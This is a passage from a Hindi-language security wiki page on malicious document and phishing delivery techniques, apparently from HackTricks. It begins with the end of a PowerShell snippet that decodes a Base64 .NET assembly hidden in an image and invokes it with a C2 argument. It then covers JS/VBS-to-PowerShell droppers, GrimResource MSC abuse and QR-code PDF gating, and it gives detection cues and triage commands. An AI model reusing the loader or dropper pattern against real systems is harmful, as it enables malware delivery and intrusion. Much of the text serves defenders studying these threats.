$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

टिप्पणियाँ
- यह ATT&CK T1027.003 (स्टेगनोग्राफ़ी/मार्कर छिपाना) है।<sup>[[6]](#references)</sup> अलग-अलग अभियानों में मार्कर भिन्न होते हैं।
- असेंबली लोड करने से पहले आम तौर पर AMSI/ETW बायपास और स्ट्रिंग डीओबफ़स्केशन किए जाते हैं।
- खोज: ज्ञात सीमांककों के लिए डाउनलोड की गई छवियों को स्कैन करें; ऐसी PowerShell गतिविधि पहचानें जो छवियों तक पहुँचती है और तुरंत Base64 ब्लॉब डिकोड करती है।

स्टेगो टूल और डेटा निकालने की तकनीकें भी देखें:

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>JS/VBS ड्रॉपर → Base64 PowerShell स्टेजिंग

बार-बार दिखाई देने वाला शुरुआती चरण एक छोटा, अत्यधिक अस्पष्ट किया गया `.js` या `.vbs` होता है, जो किसी आर्काइव के भीतर भेजा जाता है। इसका एकमात्र उद्देश्य एम्बेडेड Base64 स्ट्रिंग को डिकोड करना और HTTPS पर अगले चरण को शुरू करने के लिए `-nop -w hidden -ep bypass` के साथ PowerShell लॉन्च करना है।<sup>[[5]](#references)</sup>

ढाँचे का तर्क (अमूर्त):
- अपनी फ़ाइल की सामग्री पढ़ें
- कचरा स्ट्रिंगों के बीच Base64 ब्लॉब ढूँढ़ें
- ASCII PowerShell में डिकोड करें
- `wscript.exe`/`cscript.exe` से `powershell.exe` चलाकर निष्पादित करें

खोज के संकेत
- आर्काइव किए गए JS/VBS अटैचमेंट, जो कमांड लाइन में `powershell.exe` को `-enc`/`FromBase64String` के साथ शुरू करते हैं।
- उपयोगकर्ता के टेम्प पाथ से `wscript.exe` द्वारा `powershell.exe -nop -w hidden` लॉन्च करना।

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>निष्पादन कंटेनर के रूप में MSC दस्तावेज़ (GrimResource)

Microsoft Management Console फ़ाइलें (`.msc`) XML कंसोल परिभाषाएँ होती हैं, जिन्हें आम तौर पर `mmc.exe` से खोला जाता है। **GrimResource** , पुराने XSS प्रिमिटिव वाले `apds.dll` संसाधन के `StringTable` संदर्भ का दुरुपयोग करता है, इसलिए, तैयार किए गए कंसोल को खोलने पर उपयोगकर्ता के सिस्टम में `mmc.exe` के भीतर JavaScript चलने लगती है। देखे गए नमूनों में `transformNode`-आधारित अस्पष्टीकरण को **DotNetToJScript** के साथ मिलाकर, सामान्य Office मैक्रो मार्ग के बिना .NET पेलोड इंस्टैंशिएट किया गया।<sup>[[9]](#references)</sup>

स्थिर ट्रायाज के लिए, किसी अविश्वसनीय MSC को टेक्स्ट के रूप में देखें और उस पर **डबल-क्लिक न करें** :<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

रनटाइम में उच्च-सिग्नल वाले संकेत हैं: `mmc.exe` द्वारा CLR या स्क्रिप्ट घटकों को लोड करना, नेटवर्क कनेक्शन बनाना, या `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` या किसी अनपेक्षित एक्ज़ीक्यूटेबल को शुरू करना। यह फ़ॉर्मैट वैध है, इसलिए डिटेक्शन में हर MSC को ब्लॉक करने के बजाय **उत्पत्ति + संदिग्ध XML/स्क्रिप्ट सामग्री + `mmc.exe` का व्यवहार** सहसंबंधित करना चाहिए।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF/QR रीडायरेक्टर और पेलोड गेटिंग

किसी PDF के उपयोगी होने के लिए उसमें एक्सप्लॉइट होना ज़रूरी नहीं है। हाल के अभियानों में, सामान्य दिखने वाले दस्तावेज़ में **QR कोड या सामान्य लिंक** रखा जाता है, ब्राउज़र सत्र को ईमेल नियंत्रणों से बाहर ले जाया जाता है, और प्राप्तकर्ता के ईमेल पते के अनुसार गंतव्य को वैयक्तिकृत किया जाता है। Microsoft ने 2025 की ऐसी PDFs का दस्तावेज़ीकरण किया जिनके QR URL हर प्राप्तकर्ता के लिए अलग थे और RaccoonO365 के क्रेडेंशियल चुराने वाले इन्फ्रास्ट्रक्चर तक ले जाते थे; एक समानांतर चेन में IP/पर्यावरण-आधारित गेटिंग का उपयोग करके चुने हुए विज़िटरों को JavaScript/MSI पाथ, लेकिन स्कैनरों या अनुमति-रहित क्लाइंटों को एक अहानिकर PDF लौटाई जाती थी।<sup>[[10]](#references)</sup>

PDF की दोनों तरह की गतिविधियों और रेंडर किए गए QR कोडों की जाँच करें। QR कोड को निकालने योग्य इमेज के रूप में रखने के बजाय वेक्टर के रूप में भी बनाया जा सकता है, इसलिए एम्बेडेड इमेज निकालने के साथ-साथ हर पेज को रास्टराइज़ करें:

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

बिना प्रमाणित हुए, किसी पृथक विश्लेषण प्रणाली से डिकोड किए गए गंतव्यों और रीडायरेक्ट की जाँच करें। शिकार-जाँच के लिए उपयोगी विशेषताओं में लगभग खाली ईमेल बॉडी वाले केवल-QR PDF, क्वेरी पैरामीटर में एम्बेड किया गया प्राप्तकर्ता का ईमेल, प्रतिष्ठित होस्टिंग सेवाओं से होकर होने वाले कई रीडायरेक्ट, और IP, भौगोलिक स्थान, कुकी, रेफ़रर या यूज़र एजेंट के अनुसार लौटाई जाने वाली अलग-अलग सामग्री शामिल हैं। नियंत्रित प्रोफ़ाइलों के साथ अनुरोधों की तुलना करें, क्योंकि एक सैंडबॉक्स फ़ेच को केवल छलावे वाली सामग्री मिल सकती है।<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>NTLM हैश चुराने वाली Windows फ़ाइलें

**NTLM क्रेडेंशियल चुराने के तरीकों** वाला पृष्ठ देखें:

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [HTB Job – LibreOffice मैक्रो → IIS वेबशेल → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – ZipLine अभियान: अमेरिकी कंपनियों को निशाना बनाता एक परिष्कृत फ़िशिंग हमला](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la Mode: चीन-थीम वाले लोडर चेन के ज़रिए Dropping Elephant की कार्य-पद्धति पर नज़र](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [TypeLib को हाईजैक करें – COM पर्सिस्टेंस की नई तकनीक (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – PhantomVAI लोडर कई प्रकार के इन्फ़ोस्टीलर पहुँचाता है](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – स्टेगनोग्राफ़ी (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – प्रोसेस हॉलोइंग (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – विश्वसनीय डेवलपर यूटिलिटी के ज़रिए प्रॉक्सी निष्पादन: MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
- [9] [Elastic Security Labs – GrimResource: शुरुआती पहुँच और बचाव के लिए Microsoft Management Console](https://www.elastic.co/security-labs/threat-command/grimresource)
- [10] [Microsoft Security Blog – ख़तरा पैदा करने वाले कर्ता कर-सीज़न का फ़ायदा उठाकर टैक्स-थीम वाले फ़िशिंग अभियान चलाते हैं](https://www.microsoft.com/en-us/security/blog/2025/04/03/threat-actors-leverage-tax-season-to-deploy-tax-themed-phishing-campaigns/)
- [11] [Cisco Talos – UAT-11587 डिलीवरी चेन और Antino बैकडोर](https://blog.talosintelligence.com/china-nexus-uat-11587-targets-government-and-policy-organizations-across-asia-with-antino-backdoor/)
- [12] [FortiGuard Labs - BITTER ने PapRAT के साथ अपने शस्त्रागार का विस्तार किया](https://www.fortinet.com/blog/threat-research/bitter-expands-its-arsenal-with-paprat)
- [13] [Microsoft Learn - ftp कमांड](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/ftp)
- [14] [LOLBAS - Ftp.exe](https://lolbas-project.github.io/lolbas/Binaries/Ftp/)
- [15] [Microsoft Learn - कस्टम एक्शन प्रकार 2](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-type-2)
- [16] [Microsoft Learn - कस्टम एक्शन रिटर्न प्रोसेसिंग विकल्प](https://learn.microsoft.com/en-us/windows/win32/msi/custom-action-return-processing-options)
- [17] [Virus Bulletin - गोरबाग: सीमा पर ऑर्क (श्वेत पत्र)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [18] [ESET Research - गोरबाग: सीमा पर ऑर्क्स, यूक्रेन से खुफिया जानकारी जुटाते हुए](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)

{{#include ../../banners/hacktricks-training.md}}
